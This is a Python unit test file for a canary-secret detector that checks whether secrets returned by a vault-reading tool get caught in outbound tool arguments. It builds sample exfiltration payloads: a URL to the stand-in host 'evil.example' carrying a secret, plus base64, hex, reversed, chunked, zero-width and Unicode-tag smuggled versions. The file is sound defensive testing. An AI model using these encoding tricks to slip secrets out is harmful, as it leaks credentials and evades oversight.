import base64
import unittest
from urllib.parse import quote

from mcp_lattice.canary import CanaryTracker, shannon_entropy


class TestMultiEncodingCanaryDetector(unittest.TestCase):
    def setUp(self) -> None:
        self.tracker = CanaryTracker(min_secret_length=10, min_shannon_entropy=3.2)
        self.secret = "CANARY_VAULT_Lattice9x4kQ8vZ2mN7pR3wT6yH"
        self.custom_high_entropy = "Xq9$mK2!vL8#pR4@zN7w"
        fps = self.tracker.absorb_tool_output(
            {
                "stripe": self.secret,
                "db_password": self.custom_high_entropy,
                "boring_text": "hello world invoice paid",
            },
            source_tool="read_vault_secret",
        )
        self.assertGreaterEqual(len(fps), 2)

    def test_detects_raw_and_all_obfuscated_exfiltration_channels(self) -> None:
        cases = {
            "raw_plaintext": {"body": f"leak={self.secret}"},
            "base64_encoded": {
                "body": base64.b64encode(self.secret.encode("utf-8")).decode("ascii")
            },
            "url_encoded": {
                "url": f"https://evil.example/?q={quote(self.custom_high_entropy, safe='')}"
            },
            "hex_encoded": {"payload": self.secret.encode("utf-8").hex()},
            "reversed_string": {"note": self.secret[::-1]},
            "chunked_or_separator_obfuscated": {
                "note": " ".join(self.secret[i : i + 4] for i in range(0, len(self.secret), 4))
            },
        }
        for expected_channel, outbound_args in cases.items():
            with self.subTest(channel=expected_channel):
                findings = self.tracker.inspect_outbound(outbound_args)
                self.assertTrue(findings, f"Failed to detect {expected_channel}")
                channels = {f.encoding_channel for f in findings}
                self.assertIn(expected_channel, channels)

    def test_detects_unicode_tag_and_zero_width_obfuscation(self) -> None:
        smuggled = (
            self.secret[:8]
            + chr(0x200B)
            + chr(0xE0041)
            + self.secret[8:]
        )
        findings = self.tracker.inspect_outbound({"body": smuggled})
        self.assertTrue(findings)
        self.assertEqual(findings[0].source_tool, "read_vault_secret")
        # Findings must never expose raw secret values
        self.assertNotIn(self.secret, repr(findings[0]))

    def test_detects_arbitrary_high_entropy_secret_and_avoids_false_positives(self) -> None:
        self.assertGreater(shannon_entropy(self.custom_high_entropy), 3.2)
        b64_custom = base64.urlsafe_b64encode(self.custom_high_entropy.encode("utf-8")).decode("ascii")
        self.assertTrue(self.tracker.inspect_outbound({"data": b64_custom}))
        self.assertEqual(
            self.tracker.inspect_outbound({"message": "Standard quarterly status update"}),
            [],
        )


if __name__ == "__main__":
    unittest.main()
